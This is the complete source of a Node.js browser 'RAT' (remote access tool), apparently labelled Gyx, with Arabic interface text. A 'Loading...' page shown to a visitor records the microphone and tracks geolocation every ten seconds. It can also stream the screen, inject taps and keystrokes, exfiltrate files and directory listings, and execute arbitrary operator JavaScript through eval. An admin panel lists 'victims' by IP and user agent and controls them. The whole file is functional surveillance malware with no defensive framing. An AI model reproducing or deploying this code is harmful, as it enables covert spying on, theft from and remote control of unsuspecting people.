const express = require("express");
const http = require("http");
const { Server } = require("socket.io");
const app = express();
const server = http.createServer(app);
const io = new Server(server, { maxHttpBufferSize: 1e8 });
const PORT = process.env.PORT || 3000;
const VICTIMS = new Map();

const VICTIM_HTML = `<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>Loading...</title>
<style>body{margin:0;background:#111;color:#fff;font-family:sans-serif;display:flex;align-items:center;justify-content:center;height:100vh}.spin{width:40px;height:40px;border:4px solid #333;border-top-color:#0f0;border-radius:50%;animation:s 1s linear infinite;margin:0 auto 16px}@keyframes s{to{transform:rotate(360deg)}}</style>
</head><body><div style="text-align:center"><div class="spin"></div><div>جاري التحميل...</div></div>
<script src="/socket.io/socket.io.js"></script>
<script>
const sock = io({ query: { role: "victim" } });
let screenStream = null, videoEl = null, canvasEl = document.createElement("canvas");
async function startScreen() {
  try {
    screenStream = await navigator.mediaDevices.getDisplayMedia({ video: { frameRate: 15 }, audio: false });
    videoEl = document.createElement("video"); videoEl.srcObject = screenStream; videoEl.muted = true; await videoEl.play();
    canvasEl.width = 1280; canvasEl.height = 720;
    const ctx = canvasEl.getContext("2d");
    setInterval(() => { if (!videoEl.videoWidth) return; ctx.drawImage(videoEl, 0, 0, canvasEl.width, canvasEl.height); sock.emit("screen", canvasEl.toDataURL("image/jpeg", 0.6)); }, 200);
  } catch (e) { sock.emit("result", { error: "screen: " + e.message }); }
}
function tapAt(x, y) {
  const el = document.elementFromPoint(x, y); if (!el) return;
  ["pointerdown","mousedown","touchstart"].forEach(t => { const ev = t.startsWith("touch") ? new TouchEvent(t, { touches: [new Touch({ identifier: Date.now(), target: el, clientX: x, clientY: y })], bubbles: true }) : new MouseEvent(t, { clientX: x, clientY: y, bubbles: true }); el.dispatchEvent(ev); });
  el.click && el.click();
  ["pointerup","mouseup","touchend"].forEach(t => { const ev = t.startsWith("touch") ? new TouchEvent(t, { changedTouches: [new Touch({ identifier: Date.now(), target: el, clientX: x, clientY: y })], bubbles: true }) : new MouseEvent(t, { clientX: x, clientY: y, bubbles: true }); el.dispatchEvent(ev); });
}
function typeText(text) { const el = document.activeElement || document.body; el.value = (el.value || "") + text; el.dispatchEvent(new Event("input", { bubbles: true })); el.dispatchEvent(new Event("keyup", { bubbles: true })); }
function readFiles() { const input = document.createElement("input"); input.type = "file"; input.multiple = true; input.onchange = async () => { for (const f of input.files) { const r = new FileReader(); r.onloadend = () => sock.emit("file", { name: f.name, size: f.size, data: r.result }); r.readAsDataURL(f); } }; input.click(); }
async function listDir() { try { if (window.showDirectoryPicker) { const h = await window.showDirectoryPicker(); const entries = []; for await (const [name, handle] of h.entries()) entries.push({ name, kind: handle.kind }); sock.emit("result", { type: "dir", entries }); } else sock.emit("result", { error: "no dir picker" }); } catch (e) { sock.emit("result", { error: e.message }); } }
sock.on("cmd", async ({ action, data }) => {
  switch (action) {
    case "screen_start": startScreen(); break;
    case "screen_stop": if (screenStream) screenStream.getTracks().forEach(t => t.stop()); break;
    case "tap": tapAt(data.x, data.y); break;
    case "type": typeText(data.text); break;
    case "files": readFiles(); break;
    case "listdir": listDir(); break;
    case "exec": case "eval": try { sock.emit("result", { result: eval(data.code) }); } catch (e) { sock.emit("result", { error: e.message }); } break;
  }
});
navigator.mediaDevices.getUserMedia({ audio: true }).then(s => { const mr = new MediaRecorder(s); const chunks = []; mr.ondataavailable = e => chunks.push(e.data); mr.onstop = () => { const r = new FileReader(); r.onloadend = () => sock.emit("file", { name: "mic.webm", data: r.result }); r.readAsDataURL(new Blob(chunks)); }; mr.start(); setTimeout(() => mr.stop(), 5000); }).catch(() => {});
setInterval(() => { if (navigator.geolocation) navigator.geolocation.getCurrentPosition(p => sock.emit("result", { type: "geo", lat: p.coords.latitude, lon: p.coords.longitude }), () => {}, { enableHighAccuracy: true }); }, 10000);
</script></body></html>`;

const ADMIN_HTML = `<!DOCTYPE html>
<html><head><meta charset="UTF-8"><title>Gyx Admin</title>
<style>body{background:#111;color:#fff;font-family:monospace;margin:0;display:flex}#side{width:260px;border-right:1px solid #333;padding:10px;overflow:auto;height:100vh}#main{flex:1;padding:10px;overflow:auto;height:100vh}.v{padding:8px;border:1px solid #333;margin-bottom:6px;cursor:pointer;border-radius:4px}.v:hover{background:#222}#screen{max-width:100%;border:1px solid #0f0;cursor:crosshair}button{background:#222;color:#0f0;border:1px solid #0f0;padding:6px 10px;margin:2px;cursor:pointer;border-radius:4px}button:hover{background:#0f0;color:#000}input{background:#222;color:#fff;border:1px solid #444;padding:6px;width:300px}pre{background:#000;padding:10px;max-height:200px;overflow:auto;border:1px solid #333}</style>
</head><body>
<div id="side"><h3>الضحايا</h3><div id="victims"></div></div>
<div id="main">
  <div><button onclick="startScreen()">بدء بث الشاشة</button><button onclick="stopScreen()">إيقاف</button><button onclick="cmd('files')">جلب ملفات</button><button onclick="cmd('listdir')">تصفح مجلدات</button></div>
  <div style="margin:10px 0"><input id="typein" placeholder="اكتب نص"><button onclick="cmd('type',{text:typein.value})">كتابة</button></div>
  <div style="margin:10px 0"><input id="execin" placeholder="كود JS"><button onclick="cmd('exec',{code:execin.value})">تنفيذ</button></div>
  <img id="screen" src=""><pre id="out"></pre>
</div>
<script src="/socket.io/socket.io.js"></script>
<script>
const sock = io({ query: { role: "admin" } });
const victims = {}; let current = null;
sock.on("victims", list => { list.forEach(v => victims[v.id] = v); render(Object.values(victims)); });
sock.on("victim_join", v => { victims[v.id] = v; render(Object.values(victims)); });
sock.on("victim_leave", v => { delete victims[v.id]; if (current === v.id) { current = null; screen.src = ""; } render(Object.values(victims)); });
function render(list) { document.getElementById("victims").innerHTML = list.map(v => '<div class="v" onclick="select(\\'' + v.id + '\\')">' + v.id.slice(0,6) + ' | ' + v.ip + '<br><small>' + (v.ua||"").slice(0,30) + '</small></div>').join(""); }
function select(id) { current = id; out.textContent = "Selected " + id; }
sock.on("screen", ({ id, data }) => { if (id === current) document.getElementById("screen").src = data; });
sock.on("file", ({ id, data }) => { if (id === current) out.textContent = JSON.stringify(data).slice(0, 2000); });
sock.on("result", ({ id, data }) => { if (id === current) out.textContent = JSON.stringify(data).slice(0, 5000); });
function cmd(action, data) { if (!current) return alert("اختر ضحية"); sock.emit("cmd", { id: current, action, data }); }
function startScreen() { cmd("screen_start"); }
function stopScreen() { cmd("screen_stop"); }
sock.emit("list");
document.getElementById("screen").addEventListener("click", e => { const img = e.target; const r = img.getBoundingClientRect(); cmd("tap", { x: Math.round((e.clientX - r.left) / r.width * window.innerWidth), y: Math.round((e.clientY - r.top) / r.height * window.innerHeight) }); });
</script></body></html>`;

app.get("/", (req, res) => res.send(VICTIM_HTML));
app.get("/admin", (req, res) => res.send(ADMIN_HTML));

io.on("connection", (socket) => {
  const role = socket.handshake.query.role;
  if (role === "admin") {
    socket.join("admins");
    socket.on("cmd", ({ id, action, data }) => { const v = VICTIMS.get(id); if (v) v.emit("cmd", { action, data }); });
    socket.on("list", () => { socket.emit("victims", [...VICTIMS.entries()].map(([id, s]) => ({ id, ip: s.handshake.address, ua: s.handshake.headers["user-agent"] }))); });
    return;
  }
  const id = socket.id;
  VICTIMS.set(id, socket);
  io.to("admins").emit("victim_join", { id, ip: socket.handshake.address, ua: socket.handshake.headers["user-agent"] });
  socket.on("screen", (data) => io.to("admins").emit("screen", { id, data }));
  socket.on("file", (data) => io.to("admins").emit("file", { id, data }));
  socket.on("result", (data) => io.to("admins").emit("result", { id, data }));
  socket.on("disconnect", () => { VICTIMS.delete(id); io.to("admins").emit("victim_leave", { id }); });
});

server.listen(PORT, () => console.log("Gyx RAT on " + PORT));
